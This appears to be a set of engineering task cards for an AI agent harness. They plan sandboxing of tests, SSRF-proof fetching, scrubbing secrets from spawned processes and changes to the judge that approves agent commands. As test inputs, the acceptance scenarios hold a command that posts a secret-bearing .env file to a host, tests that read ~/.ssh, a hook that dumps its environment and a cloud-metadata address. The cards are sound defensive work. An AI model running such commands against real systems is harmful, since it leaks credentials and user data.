### T54: Run tip tests and the grader's suite inside the host box       [risk: high]

**Depends on:** T52, T44
**Files:** `lib/lain/grader/test_harness.rb`, `lib/lain/cli/epic_driver/factory.rb`,
`spec/lain/grader/test_harness_spec.rb`, `spec/lain/cli/epic_driver/tip_tests_spec.rb`,
`spec/lain/cli/epic_driver/factory_spec.rb`
**Reuse:** `HostBox` (T52); `DeclaredHarness.for(layout)` (`factory.rb:1583-1597`)
**Shared-file wiring:** none
**Reachable from:** `CLI::EpicDriver::Factory#tip_tests` (`factory.rb:599`) -> `DeclaredHarness.for` ->
`Grader::TestHarness.new(root, adapter:, timeout:, box: HostBox.detect)`

**Acceptance criteria**

```gherkin
Scenario: the epic tip tests run in the box and the result file survives
  Given a TestHarness over a temp project with an rspec adapter and a box
  When it runs the suite
  Then the result file written by the adapter inside the box is read back and the Run counts match an unboxed run
```
Spec file: `spec/lain/grader/test_harness_spec.rb` (tag `:seam`)

```gherkin
Scenario: a suite that reads the real home or the network fails inside the box
  Given a test that reads ~/.ssh and one that connects out
  When the harness runs them
  Then both fail, and the Run reports them as failed examples
```
Spec file: `spec/lain/grader/test_harness_spec.rb`

```gherkin
Scenario: production tip tests are built with the real box
  Given the driver Factory
  When it builds tip_tests for a layout
  Then the harness it builds holds a HostBox from detect, not EnvOnly by default
```
Spec file: `spec/lain/cli/epic_driver/factory_spec.rb`

**Interface**

```ruby
Lain::Grader::TestHarness.new(root, adapter: nil, timeout: DEFAULT_TIMEOUT,
                              shell_out_factory: Shell::Out.public_method(:new),
                              box: Isolation::HostBox::EnvOnly)   # specs and the bench keep the unboxed default
```

**Stop and report if:**
- `Dir.mktmpdir("lain-test-harness")` is created under the system tmp, which the box makes a tmpfs; the result
  directory must be bound writable (`writable:`) or the parse reads an empty file. This is the card's first trap.
- The cargo adapter's `cargo metadata` (`adapter/cargo.rb:210`) runs on the host before the box (T59 gives it an env).
- `Grader::LeaseHarness`, `Sealed`, `ThreeArm` and `MutationReinsertion` default `harness: TestHarness.public_method(:new)`;
  they are bench-only and keep the unboxed default. Do not wire them here; name them in your report.
- `TipTests#suite` passes `GIT_CONTEXT_SCRUB`; keep it, the box does not replace it.

---

### T55: Run worker fast checks inside the host box       [risk: medium]

**Depends on:** T52; also after T5 (they edit the same files; order set at assembly)
**Files:** `lib/lain/isolation/worker_checks.rb`, `spec/lain/isolation/worker_checks_spec.rb`
**Reuse:** `HostBox` (T52)
**Shared-file wiring:** none
**Reachable from:** `Isolation::Checked.configured` (`lib/lain/isolation/checked.rb:42`) <- `CLI::Wiring`
(`wiring.rb:835`) and `CLI::EpicDriver::Factory#checks` (`factory.rb:720`)

**Acceptance criteria**

```gherkin
Scenario: a worker's check and lint commands run in the box over the worker's tree
  Given WorkerChecks with a check command that lists ~/.ssh and writes a file in the tree
  When the check runs
  Then ~/.ssh is absent, the file lands in the worker's tree, and untracked output is swept as before
```
Spec file: `spec/lain/isolation/worker_checks_spec.rb`

**Stop and report if:**
- `WorkerChecks#run` creates its scratch dir under the worker's own tree (`worker_checks.rb:261`), so the bind of the tree
  already covers it. If a check needs the git dir of a linked worktree (the box must bind it), say how.
- This site is not in the brief's list (verify, tip tests, grader). It is the same class and `effect-inventory.md` 1c
  names it "same as the verifier". If the main session wants it left out, delete this card; nothing depends on it.

---

### T56: Resolve then check in `web_fetch`, and connect to the checked address       [risk: high]

**Depends on:** none
**Files:** `lib/lain/tools/web_fetch.rb`, `spec/lain/tools/web_fetch_spec.rb`
**Reuse:** `Tools::WebFetch::NonRoutable` (`web_fetch.rb:127-195`, `SUBNETS`); the per-hop `follow` loop (`:597`)
**Shared-file wiring:** none
**Reachable from:** `CLI::Wiring` toolset (`lib/lain/cli/wiring.rb:159`, `Lain::Tools::WebFetch.new(spill:)`) and
`CLI::EpicSubmit#union` (`lib/lain/cli/epic_submit.rb:1272`)

**Spike result** (`planning/trial-retrospective-research-2026-11/spike-faraday-pin.md`): pin with `Faraday.new(headers: h) { |f| f.adapter(:net_http) { |http| http.ipaddr = checked_ip } }`. With faraday 2.15.1 and faraday-net_http 3.5.0 a pinned request keeps SNI, the `Host` header and certificate verification for the original name, and a cert for another name still fails when pinned. Build one connection per hop, since `ipaddr` is fixed per `Net::HTTP`; `WebFetch#follow` already follows redirects by hand, so each hop is resolved, checked and pinned, and the injected `connection:` becomes a per-hop factory taking the checked IP. Do not add `follow_redirects`. An `HTTP_PROXY` in the env bypasses the pin, so the card clears it for this connection.

**Acceptance criteria**

```gherkin
Scenario: a public name whose A record is link-local is refused
  Given a resolver that answers 169.254.169.254 for "metadata.example"
  When web_fetch is asked for http://metadata.example/latest
  Then the result is an error naming the link-local range and no connection was made
```
Spec file: `spec/lain/tools/web_fetch_spec.rb`

```gherkin
Scenario: the connection goes to the address that was checked
  Given a resolver that answers 93.184.216.34 first and 127.0.0.1 on a second lookup (a rebind)
  When web_fetch fetches the name
  Then the connection was opened to 93.184.216.34 and the second lookup never happened
```
Spec file: `spec/lain/tools/web_fetch_spec.rb`

```gherkin
Scenario: every redirect hop is resolved and checked again
  Given a public host that redirects to a name resolving to 10.0.0.5
  When web_fetch follows it
  Then the second hop is refused as private
```
Spec file: `spec/lain/tools/web_fetch_spec.rb`

```gherkin
Scenario: a name with one public and one blocked address is refused
  Given a resolver that answers both 93.184.216.34 and ::1
  When fetched
  Then it is refused (every address must pass)
```
Spec file: `spec/lain/tools/web_fetch_spec.rb`

**Interface**

```ruby
Lain::Tools::WebFetch.new(connection: nil, byte_cap:, redirect_cap:, spill:,
                          resolver: Resolv.method(:getaddresses))   # resolver is a seam for specs; production uses the real one
```

**Stop and report if:**
- The pin shape in the spike result above fails against the real `web_fetch` connection (for example an adapter other than net_http is in use)
  (`Net::HTTP#ipaddr=` via `conn.adapter :net_http { |http| http.ipaddr = ip }`). If it cannot, prove with a throwaway
  TLS test against a local server before choosing another route; do not fall back to check-then-connect-by-name,
  which `web_fetch.rb:120-126` names as the open hole.
- `spec/lain/tools/web_fetch/` holds specs that use a stub `connection:`; they must stay green (the injected
  connection path skips pinning only when a test connection is given, and that exception is named in the spec).
- Cluster D's `AddressClass` will later own the range table. This card edits `NonRoutable` in place and does not
  extract it.

---

### T58: Add a helper that unsets secret-shaped names from a spawn's env       [risk: low]

**Depends on:** none
**Files:** `lib/lain/exec/secret_names.rb` (new), `spec/lain/exec/secret_names_spec.rb` (new)
**Reuse:** `Exec::ChildEnv::SECRET` (`lib/lain/exec/child_env.rb`, read only; T51 edits the same file elsewhere)
**Shared-file wiring:** none
**Reachable from:** `Isolation::Checkout#spawned` and the cargo adapter (T59)

**Acceptance criteria**

```gherkin
Scenario: every secret-shaped name in the process env maps to nil
  Given an env with ANTHROPIC_API_KEY, GH_TOKEN, AWS_SECRET_ACCESS_KEY, SSH_AUTH_SOCK, DB_PASSWORD and PATH, HOME
  When SecretNames.unset(env) is called
  Then the first 5 map to nil and PATH and HOME are absent from the result
```
Spec file: `spec/lain/exec/secret_names_spec.rb`

```gherkin
Scenario: a caller keeps one name on purpose
  Given the same env
  When SecretNames.unset(env, keep: ["SSH_AUTH_SOCK"]) is called
  Then SSH_AUTH_SOCK is absent from the result and the other 4 map to nil
```
Spec file: `spec/lain/exec/secret_names_spec.rb`

**Interface**

```ruby
module Lain::Exec::SecretNames
  # @return [Hash{String => nil}] Process.spawn semantics: nil deletes the name in the child
  def self.unset(env = ENV, keep: []); end
end
```

**Stop and report if:**
- `ChildEnv::SECRET` (`/KEY|TOKEN|SECRET|PASSW|CREDENTIAL|AUTH_SOCK/i`) also matches names git needs: `GIT_ASKPASS` no,
  `SSH_AUTH_SOCK` yes (pushes over ssh), `GIT_SSH_COMMAND` no. List any other match among git's own variables in your report.

---

### T59: Spawn git on agent-written repositories and `cargo metadata` without secret-shaped env       [risk: high]

**Depends on:** T58; also after T5, T6 (they edit the same files; order set at assembly)
**Files:** `lib/lain/isolation/checkout.rb`, `lib/lain/forge/promotion.rb`,
`lib/lain/grader/test_harness/adapter/cargo.rb`, `spec/lain/isolation/checkout_spec.rb`,
`spec/lain/isolation/checkout_calls_spec.rb`, `spec/lain/forge/promotion_spec.rb`,
`spec/lain/grader/test_harness/adapter/cargo_spec.rb`
**Reuse:** `Exec::SecretNames` (T58); `Checkout#spawned` (`checkout.rb:242`), the single choke point for lain's git
**Shared-file wiring:** none
**Reachable from:** every `Isolation::Checkout` and `WalkedCheckout` (landing, handback, git_show, review fetch, subagent
probes); `Grader::TestHarness::Adapter::Cargo` via `TestHarness`

**Acceptance criteria**

```gherkin
Scenario: a git hook or filter run by lain sees no provider key
  Given ANTHROPIC_API_KEY and GH_TOKEN in the process env and a repository whose .git/hooks/post-commit dumps its env
  When a Checkout commits
  Then the hook's dump holds neither name
```
Spec file: `spec/lain/isolation/checkout_spec.rb`

```gherkin
Scenario: promotion's push keeps the ssh agent
  Given SSH_AUTH_SOCK in the env
  When Forge::Promotion pushes through its checkout
  Then the push's env still holds SSH_AUTH_SOCK
```
Spec file: `spec/lain/forge/promotion_spec.rb`

```gherkin
Scenario: cargo metadata runs with an explicit env
  Given the cargo adapter over a temp project and an env holding a token
  When it asks cargo metadata
  Then the spawn was given an environment hash that unsets the token
```
Spec file: `spec/lain/grader/test_harness/adapter/cargo_spec.rb`

**Stop and report if:**
- A spec in `checkout_calls_spec.rb` asserts the exact environment hash a spawn receives (it pins `GIT_SPAWN_ENV`);
  the added nil entries change it. Fix by asserting the subset, not by removing the scrub.
- A credential helper named by a project's git config (`credential.helper`) reads a secret-shaped env name (for
  example a `GH_TOKEN` via `gh auth git-credential`). Fetch over https in `review/source/github_pr.rb:420` and
  `Forge::Promotion` may rely on it; if a spec or a manual `git ls-remote` shows a regression, add the name to `keep:`
  for that caller only.
- `Isolation::Checkout` is edited by cluster A's `GitEnv` and `GIT_CONTEXT_SCRUB` cards (see notes); land after them.

---

### T60: Guard spawns that pass no `environment:` with a named allowlist       [risk: low]

**Depends on:** T58, T59
**Files:** `spec/lain/shell/spawn_env_spec.rb` (new)
**Reuse:** `spec/lain/comment_census_spec.rb` or `spec/zeitwerk_spec.rb` scan style; the site list in
`planning/trial-retrospective-research-2026-11/effect-inventory.md` section 1
**Shared-file wiring:** none
**Reachable from:** deferred: a spec-only guard, run by `rake pspec`

**Acceptance criteria**

```gherkin
Scenario: every Shell::Out or factory spawn in lib passes an environment or is named
  Given every call of Shell::Out.new and of a *_factory.call or @shell_out.call under lib/
  When the call has no environment: keyword
  Then its file and method are in the spec's named allowlist, each with a one-word reason (human step, lain's own tmux, read-only ps)
```
Spec file: `spec/lain/shell/spawn_env_spec.rb`

```gherkin
Scenario: the guard fails on a planted spawn
  Given a temp lib file with Shell::Out.new("git", "log") and no environment
  When the scan runs
  Then it reports that site
```
Spec file: `spec/lain/shell/spawn_env_spec.rb`

**Stop and report if:**
- The scan cannot tell `Shell::Out.new(*argv, **options)` (options may hold the env). Treat a splat as unknown and
  allowlist by name rather than guess; list those in the report.
- More than 25 sites fall in the allowlist. The census is then too weak to be a guard; report the count.

---

### T61: Add `Limits`, a cgroup scope wrapper behind a probe       [risk: medium]

**Depends on:** none
**Files:** `lib/lain/limits.rb` (new, namespace docstring), `lib/lain/limits/scope.rb` (new),
`lib/lain/limits/none.rb` (new), `spec/lain/limits/scope_spec.rb` (new), `spec/lain/limits/none_spec.rb` (new)
**Reuse:** `planning/trial-retrospective-research-2026-11/oss-deep.md` Pick 1 (verified flags: `systemd-run --user --scope
--slice=lain.slice -p CPUWeight= -p MemoryMax=`); `Telemetry::CapabilityDegraded`
**Shared-file wiring:** none
**Reachable from:** the `pspec` rake task (T62); `Isolation::Verifier::Command` later (not in this plan)

**Acceptance criteria**

```gherkin
Scenario: a scope puts the command under lain.slice with the limits set
  Given a Scope with cpu_weight 50 and memory_max 8G on a box with a user bus
  When it wraps `sh -c 'cat /proc/self/cgroup; cat memory.max cpu.weight from that cgroup'`
  Then the cgroup path ends in lain.slice/<scope>, memory.max reads 8589934592 and cpu.weight reads 50
```
Spec file: `spec/lain/limits/scope_spec.rb` (tag `:seam`, skipped with a reason when `systemd-run --user --scope true` fails)

```gherkin
Scenario: a property the controller does not support is caught by reading the file back
  Given a Scope asked for io_weight
  When it wraps a command
  Then the spec reads io.weight and finds no such file, and Scope reports the property as unsupported rather than trusting rc 0
```
Spec file: `spec/lain/limits/scope_spec.rb`

```gherkin
Scenario: no user bus falls back to None with a note
  Given XDG_RUNTIME_DIR unset
  When Limits.detect runs
  Then it answers Limits::None, whose wrap returns the argv unchanged, and the note says "no user bus: running unlimited"
```
Spec file: `spec/lain/limits/none_spec.rb`

```gherkin
Scenario: the wrapper is built from the parent's env, not the child's
  Given a scrubbed child env without DBUS_SESSION_BUS_ADDRESS
  When Scope#wrap is called with the parent env
  Then the returned env for the wrapper keeps XDG_RUNTIME_DIR and DBUS_SESSION_BUS_ADDRESS
```
Spec file: `spec/lain/limits/scope_spec.rb`

**Interface**

```ruby
module Lain::Limits
  Plan = Data.define(:argv, :env)
  def self.detect(env: ENV, runner: Open3.method(:capture2e)) = ...   # Scope or None, probes once
  class Scope
    def initialize(cpu_weight: nil, memory_max: nil, tasks_max: nil, slice: "lain.slice"); end
    def wrap(argv, env:) = Plan.new(...)
  end
  module None; def self.wrap(argv, env:) = Plan.new(argv:, env:); end
end
```

**Stop and report if:**
- `--slice=lain.slice` on this box lands outside `user@<uid>.service` or fails with "Unit lain.slice not found"; the
  research made it work with a nested slice name (`ossdeep-a-b.slice`). Read back the cgroup path and report it.
- `MemoryMax` counts page cache (`oss-deep.md`). Do not choose a number here; the card takes it as an argument.
- `tasks_max` set low breaks `parallel_tests` and cargo. Start unset.
- Never use `MemoryHigh`: it stalls with swap full.

---

### T62: Run `rake pspec` inside a `lain.slice` scope       [risk: medium]

**Depends on:** T61
**Files:** `Rakefile`, `spec/rakefile_spec.rb`
**Reuse:** `Limits.detect` (T61); `Isolation::SuiteLock.holding` (`Rakefile:35`)
**Shared-file wiring:** none (`Rakefile` is not on the shared list, but any other cluster that edits `Rakefile` must be
ordered with this card; none in B does)
**Reachable from:** `rake pspec`, the pre-commit hook (`rake compile check`), CI, and the verifier's configured command

**Acceptance criteria**

```gherkin
Scenario: the parallel run is a child of one scope
  Given a box with a user bus
  When rake pspec starts its parallel_rspec command
  Then the command's argv is prefixed by the scope wrapper, and the suite lock is still held around it
```
Spec file: `spec/rakefile_spec.rb`

```gherkin
Scenario: without a bus the suite runs as before
  Given Limits::None
  When rake pspec builds its command
  Then the command is byte-identical to today's
```
Spec file: `spec/rakefile_spec.rb`

```gherkin
Scenario: the cap is on the whole run, so a killed worker is not hidden
  Given memory_max sized for LAIN_SPEC_WORKERS workers
  When the run finishes
  Then the example count equals the recorded floor (CLAUDE.md: a dead worker looks like a pass)
```
Spec file: none (checked by T63's measurement)

**Stop and report if:**
- `sh({ "LAIN_SLOW" => "1" }, command)` expects a shell string; the wrapper must stay one string or an argv, not both.
- Inside the verifier's box (T53) `systemd-run` fails by design; `Limits.detect` must answer `None` there and say
  nothing. If it prints a notice into the verifier's output, the output tail changes.
- CI (`.github/workflows/*`) has no user bus; the run must not fail. This card does not edit the workflows.
- A `MemoryMax` kill is reported as exit 137 with fewer examples. State in the card's commit the number chosen and why.

---

### T63: Measure the scoped suite over 5 runs       [risk: low]

**Depends on:** T62
**Files:** `planning/cgroup-scope-measurement-2026-11.md` (new, the result), `tmp/runtime-census/` (gitignored logs)
**Reuse:** `bin/runtime-census --record`, `bin/box-state --guard`, `bin/suite-redrate`; `profiling-control-layout` (unchanged-code
control, same data in both trees, interleaved)
**Shared-file wiring:** none
**Reachable from:** deferred: a measurement, no production code

**Acceptance criteria**

```gherkin
Scenario: 5 interleaved runs with and without the scope
  Given an idle box (load under 2 at start, `bin/box-state --guard`)
  When bin/suite-redrate runs 5 rounds comparing the scoped tree and the unscoped base
  Then the report lists per tree the median wall, the runs with a failure, the failing examples by name and the example count
```
Spec file: none (a measurement; the output is the doc)

```gherkin
Scenario: the result states whether STARVED reds dropped
  Given the 5 runs
  When the doc is written
  Then it states the STARVED count per tree, the example count per run (equal across all 10), and the chosen MemoryMax and CPUWeight
```
Spec file: none

**Stop and report if:**
- The example count differs between runs of one tree: a dead worker. Stop; do not average.
- The box is under load from another session (`CLAUDE.md`: a red `pspec` is not evidence unless nothing else is
  running). `nice -n 19` and the suite lock apply.
- STARVED reds need a load the scope cannot change (the suite is CPU starved by the desktop, not by lain): say so.

---

### T64: Delete the seam decision trio       [risk: low]

**Depends on:** none
**Files:** `lib/lain/plan/seam_decision.rb`, `lib/lain/plan/calibration.rb`, `lib/lain/telemetry/seam_decision.rb`,
`spec/lain/plan/seam_decision_spec.rb`, `spec/lain/plan/calibration_spec.rb`, `spec/lain/telemetry/seam_decision_spec.rb`,
`spec/lain/telemetry/round_trip_spec.rb`, `spec/lain/telemetry_spec.rb`, `spec/lain/proxy_bytes_spec.rb`,
`spec/lain/telemetry/compaction_spec.rb`, `lib/lain/plan.rb`, `lib/lain/proxy_bytes.rb`, `lib/lain/telemetry.rb`,
`lib/lain/telemetry/handback.rb`, `lib/lain/telemetry/compaction.rb`
**Reuse:** none; `Plan::SeamPolicy` and `Plan::SIZES` stay (`plan/fork_per_step.rb:19`, `plan/linear_rewrite.rb:24` use them)
**Shared-file wiring:** hand back the edits this card describes to `docs/devs/design.md` (shared).
**Reachable from:** deleted code: no production caller. Proof run before deleting:
`grep -rn "SeamDecision\|Plan::Calibration\|Plan::Seam" lib exe bin` finds only the 3 files, comments, and
`Telemetry::Carriers` self-reference

**Acceptance criteria**

```gherkin
Scenario: the suite loads and the example count drops by exactly the deleted examples
  Given the 3 files and their 3 specs removed
  When rake pspec runs
  Then it passes, and the example count equals the pre-card count minus the removed specs' examples
```
Spec file: none (a deletion; the examples removed are those of the 3 deleted spec files plus the 1 SeamDecision example
in `spec/lain/telemetry_spec.rb` and the 1 row in `round_trip_spec.rb`)

```gherkin
Scenario: no reference to a deleted constant remains
  Given the deleted constants Plan::SeamDecision, Plan::Calibration, Telemetry::SeamDecision, Carriers::SeamDecision
  When lib/, spec/ and docs/ are grepped
  Then only Plan::SeamPolicy and unrelated "Calibration" (Bench::OracleCalibration) matches remain
```
Spec file: `spec/zeitwerk_spec.rb` (existing; it fails if the loader cannot find a constant `lib/` names)

**Stop and report if:**
- `bin/zeitwerk-census` or `spec/lain/zeitwerk_census_spec.rb` lists `Carriers::SeamDecision` by name.
- A plan card or `ROADMAP.md` wires `SeamDecision` (`planning/specs/simplify-15-unreached-code.md` and
  `october-adoption.md` mention it; read them and stop if a live card names it).
- `Telemetry::Carriers` enumerates its carriers in a table that a spec checks for completeness.
- Comments that cite the deleted classes must be reworded to the reason, not deleted whole (CLAUDE.md comment rules).

---

### T65: Move `Prompt::Environment.fixed` to spec/support       [risk: low]

**Depends on:** none
**Files:** `lib/lain/prompt/environment.rb`, `spec/support/fixed_environment.rb` (new),
`spec/lain/role_spec.rb`, `spec/lain/role_prelude_wiring_spec.rb`, `spec/lain/prompt/slots_spec.rb`,
`spec/lain/cli/backend_spec.rb`
**Reuse:** the body of `Environment.fixed` (`environment.rb:28-31`) moved verbatim
**Shared-file wiring:** none (`spec/spec_helper.rb` loads `support/**/*.rb` by glob, so no edit)
**Reachable from:** the 4 spec files above; no production caller (`grep -rn "Environment.fixed" lib` finds none)

**Acceptance criteria**

```gherkin
Scenario: specs build the same fixed environment from support
  Given FixedEnvironment.call
  When slots_spec and role_spec render a prompt
  Then the bytes are identical to those rendered with the old Environment.fixed
```
Spec file: `spec/lain/prompt/slots_spec.rb`

```gherkin
Scenario: lib no longer defines a spec-only constructor
  Given Lain::Prompt::Environment
  When asked for singleton method fixed
  Then it is not defined
```
Spec file: `spec/lain/prompt/environment_spec.rb` (grep for the existing file; create the example in it)

**Stop and report if:**
- `prompt/environment.rb:71` (the "Paths shown as /home/<lain:user>/..." line) must stay; it moves in stage 2a. Do not
  touch it, and the bytes `slots_spec.rb:240` compares must keep it.
- `FixedEnvironment` must not shadow a top-level constant (CLAUDE.md "a class named for a top-level constant shadows it").

---

### T66: Delete the judge_opaque route and its arm value       [risk: medium]

**Depends on:** none
**Files:** `lib/lain/cli/switchboard.rb`, `lib/lain/approval/judge/facts.rb`, `lib/lain/approval/judged.rb`,
`lib/lain/approval/judgement.rb`, `lib/lain/approval/judge.rb`, `lib/lain/cli/exe/exec_flags.rb`,
`spec/lain/approval/judged_spec.rb`, `spec/lain/approval/judgement_spec.rb`, `spec/lain/approval/judge_spec.rb`,
`spec/lain/approval/judge_memo_spec.rb`, `spec/lain/cli/wiring/board_build_spec.rb`, `spec/lain/cli/switchboard_spec.rb`,
`spec/lain/cli/arms_spec.rb`, `spec/lain/cli_spec.rb`, `spec/lain/cli/chronicle_spec.rb`, `spec/lain/cli/chat_launch_spec.rb`
**Reuse:** `Judge::Facts::Unrouted` (what `Switchboard#opaque_over` already returns with the arm off, the only value
ever run), `Judge::Facts::Scripted`, `Judge::Facts::Resolving` (stays for the facts arm)
**Shared-file wiring:**
- `lib/lain/cli/arms.rb`: delete `:judge_opaque` from the `Data.define`; delete `JUDGE_OPAQUE`; delete its `SETS` entry; delete its `@option` line and the "Judge opaque stays off ..." sentence in the class comment; delete `#judge_opaque?`; delete `judge_opaque: :off` from `DEFAULT`.
**Reachable from:** deleted code. Proof before deleting: `Arms::DEFAULT.judge_opaque` is `:off` (`arms.rb:134-135`), never
typed, never recorded in 18 session headers (`census-and-arms.md` B1), so `judge_opaque?` is false in production.
`CLI::ChatLaunch#arms` (`chat_launch.rb:320`) builds the `Arms` that `CLI::Switchboard` read the value from at
`switchboard.rb:485`.

This card removes `judge_opaque` whole: the route the arm switched on, then the arm value, its flag and its header
key. The route goes first inside the card, so no commit holds a flag that reaches nothing.

**Acceptance criteria**

```gherkin
Scenario: an opaque command is never weighed on its programs
  Given the production Switchboard and a command whose paths cannot be named
  When the judged rung meets it
  Then Judgement answers Unweighable with reason :opaque, as it does today with the arm off
```
Spec file: `spec/lain/approval/judgement_spec.rb`

```gherkin
Scenario: the judge's prompt never says paths could not be named
  Given Judge::Place
  When the prompt is built
  Then it holds no OPAQUE_LINE and Place has no opaque member
```
Spec file: `spec/lain/approval/judge_spec.rb`

```gherkin
Scenario: the facts arm still resolves a named call
  Given judge_facts on
  When Judged weighs a plain `cat a.txt`
  Then the facts name the executable as before

Scenario: the script arm still reads a short quoted script
  Given Facts::Scripted
  When a quoted interpreter script is weighed
  Then it is routed as before
```
Spec file: `spec/lain/approval/judged_spec.rb`

```gherkin
Scenario: the flag is gone
  When `lain chat --judge-opaque on` runs
  Then Thor refuses it as an unknown option

Scenario: the header carries no judge_opaque key
  Then Arms#to_header never names judge_opaque
```
Spec file: `spec/lain/cli/arms_spec.rb`, `spec/lain/cli_spec.rb`

**Interface**

Removed: `Switchboard#opaque_over` and `@judge_opaque` (`switchboard.rb:485,632,635,670-677`), `Facts::Resolving`'s
`runs:` keyword and `NoReader` and the reading path only they reach (`facts.rb:121,304`), `Judged::Builders#opaque`
(`judged.rb:245-246,261,272-274`) and the routing at `judged.rb:335-336`, `Judgement::Weighing`'s `opaque:` argument
(`judgement.rb:78-86,309-323`), `Judge::Place#opaque` and `Judge#opaque_line`, `OPAQUE_LINE` (`judge.rb:50-55,242,333,356`),
the `--judge-opaque` flag and `ARM_JUDGE_OPAQUE` (`exec_flags.rb`).

**Stop and report if:**
- `Tools::Bash::ShellRuns` (`bash.rb:679`) is still used by `bash.rb:455` and by `Facts::Scripted`; it stays. Only
  the `runs:` reader of `Resolving` goes.
- `Judgement::REASONS` still lists `:opaque` (`judgement.rb:19`) and `Judged` maps it (`judged.rb:43,82`): the
  `Unweighable(reason: :opaque)` path stays, since an opaque call is still unweighable by default.
- `Judge::Place#opaque` is also read by `judge_memo.rb` (`judge_memo_spec.rb:57` passes `opaque: true`); read it
  before deleting the member from the memo key. If the memo key changes shape, journal records change; report it.
- `Switchboard#opaque_over` is the only user of `received_unlent` in `Resolving`; `script_over` keeps its use until T51.
- The ApprovalReplay bench (`bench/approval_replay.rb`) replays this stack; confirm its specs stay green.
- Edits to `arms.rb` are the main session's. Do not touch the file; return the diff above as text.

---

### T67: Delete the disclosure `Sinks`, `identifying` and `sent_note`       [risk: medium]

**Depends on:** T66 (shares `switchboard.rb` specs and `judged` fixtures); also after T66 (they edit the same files; order set at assembly)
**Files:** `lib/lain/approval/disclosure.rb`, `spec/lain/approval/disclosure_spec.rb`,
`spec/lain/middleware/parsed_command_spec.rb`, `spec/lain/approval/remembered_allow_spec.rb`,
`spec/lain/approval/escalation_spec.rb`, `spec/lain/approval/escalation/releasing_spec.rb`,
`spec/lain/approval/parked/queue_spec.rb`, `spec/lain/frontend/neovim/runtime/62_approval_spec.rb`,
`spec/lain/frontend/neovim/approval_view_spec.rb`, `spec/lain/cli/switchboard_spec.rb`,
`spec/lain/cli/repl/approval_surfaces_spec.rb`, `spec/lain/cli/tool_guard_spec.rb`
**Reuse:** `Disclosure::Scanner`, `holdings`, `holds_secrets?`, `digests`, `whole_files`, `binaries`, `unscanned`, `notes`
stay (`design-detail.md` section 6)
**Shared-file wiring:** none
**Reachable from:** `Middleware::ParsedCommand` builds `Disclosure.of(...)` for every bash call (`middleware/parsed_command.rb`);
the park row reads `Disclosure#notes`

**Acceptance criteria**

```gherkin
Scenario: a park row no longer names network destinations
  Given a bash call `curl -d @.env http://127.0.0.1:9/x` that reads a file holding a secret
  When Disclosure#notes is built
  Then it names the file and its secret count and has no "it names 127.0.0.1 as" line
```
Spec file: `spec/lain/approval/disclosure_spec.rb`

```gherkin
Scenario: an unnameable command still counts as secret-bearing
  Given a command Shell::Named calls opaque
  When secret_bearing? is asked
  Then it is true and containment on the park row is as before
```
Spec file: `spec/lain/approval/disclosure_spec.rb`

```gherkin
Scenario: the secret-read leave and its release still work
  Given a call that reads a file holding a secret
  When Escalation releases it with digests
  Then holdings, digests and whole_files behave as before
```
Spec file: `spec/lain/approval/escalation/releasing_spec.rb`

**Interface**

`Disclosure = Data.define(:holdings, :unnameable, :unscanned, :binaries, :digests)` (drops `:sinks` and `:identifying`).
Removed: `module Sinks` and `Sinks.identifying?` (`disclosure.rb:189-310`), `IDENTIFYING`, `SENDS`, `#sent_note`, `#identifying?`.

**Stop and report if:**
- **`unnameable` is NOT deleted by this card.** `secret_bearing?` (`disclosure.rb:368`) reads it, and
  `Parked::Queue#containment` (`parked/queue.rb:926`) uses that to decide containment for a parked call. Under the
  ladder arm an opaque command is live. Removing it would drop containment on opaque parks. The report and the brief
  list `unnameable` for deletion; the code says it is live. It goes with the ladder (stage 4b).
- `sinks` and `identifying` feed a surface: grep `lib/lain/frontend` and `lib/lain/cli` for `.sinks` and `identifying?`
  found only `disclosure.rb` at this SHA. Re-check before editing, since a park row's "sends to" line is the human's
  only view of a destination under `ask`.
- `spec/lain/cli/tool_guard_spec.rb:736` asserts `be_identifying`; that example goes with the feature.
- About 20 spec files build `Disclosure.new(holdings:, sinks: [], unnameable: false)`; each loses `sinks:`.

---

### T68: Stop counting a requester's judge denials       [risk: medium]

**Depends on:** T66, T64, T67; also after T26 (they edit the same files; order set at assembly)
**Files:** `lib/lain/approval/denial_breaker.rb`, `lib/lain/telemetry/judge_breaker_tripped.rb`,
`lib/lain/approval/judged.rb`, `lib/lain/approval/escalation.rb`, `lib/lain/cli/switchboard.rb`,
`lib/lain/cli/exe/exec_flags.rb`, `lib/lain/bench/approval_replay.rb`,
`spec/lain/approval/denial_breaker_spec.rb`, `spec/lain/telemetry/judge_breaker_tripped_spec.rb`,
`spec/lain/telemetry/round_trip_spec.rb`, `spec/lain/approval/judged_spec.rb`, `spec/lain/cli/switchboard_spec.rb`,
`spec/lain/middleware/remembered_denials_spec.rb`, `spec/lain/cli_spec.rb`, `spec/lain/cli/arms_spec.rb`,
`spec/lain/bench/approval_replay_spec.rb`, `spec/lain/approval/escalation_spec.rb`
**Reuse:** `DenialBreaker::Unbroken`, `Off`, `EscalateOnly` stay (`off` and `escalate_only` are the live values)
**Shared-file wiring:** `lib/lain/cli/arms.rb`: `JUDGE_DENIALS = %i[off escalate_only].freeze` (drop `breaker`); and hand back the edits this card describes to `planning/qa/scenarios/shell-term-approval.md`, `docs/devs/design.md` (shared).
**Reachable from:** deleted code. Proof: 0 `judge_breaker_tripped` records in 1,876 calls (`ladder-usage.md:25,91`);
`judge_denials` default `:off` (`arms.rb:135`), never typed as a flag

**Acceptance criteria**

```gherkin
Scenario: the judge is asked about every call, however many it denied
  Given a judge that denies 25 calls in a row from one requester under judge_denials off
  When each call is judged
  Then the judge is asked every time and no judge_breaker_tripped record is written
```
Spec file: `spec/lain/approval/judged_spec.rb`

```gherkin
Scenario: escalate_only still hands a deny down to the human
  Given judge_denials escalate_only
  When the judge denies a call
  Then the call is escalated to the asking rung as before
```
Spec file: `spec/lain/approval/judged_spec.rb`

```gherkin
Scenario: the breaker arm value is refused
  Given --judge-denials breaker
  When Arms.from parses it
  Then it raises Unknown naming "off, escalate_only"
```
Spec file: `spec/lain/cli/arms_spec.rb`

```gherkin
Scenario: a postponed call is no longer counted
  Given Escalation::Surfaces over a queue
  When a human postpones a call
  Then no counting hook is invoked and the postponement is recorded as before
```
Spec file: `spec/lain/approval/escalation_spec.rb`

**Interface**

Removed: the counting class (`new`, `Count`, `IN_A_ROW`, `PER_SESSION`, `tripped?`, `denied`, `approved`), `Telemetry::JudgeBreakerTripped`,
`Judged::BROKEN` and `BROKEN_NOTE`, the `@denials.tripped?` checks at `judged.rb:322,391`, the `denied`/`approved` calls at
`judged.rb:429-430` and `escalation.rb:1103`, the `--judge-denials` help text that quotes the thresholds
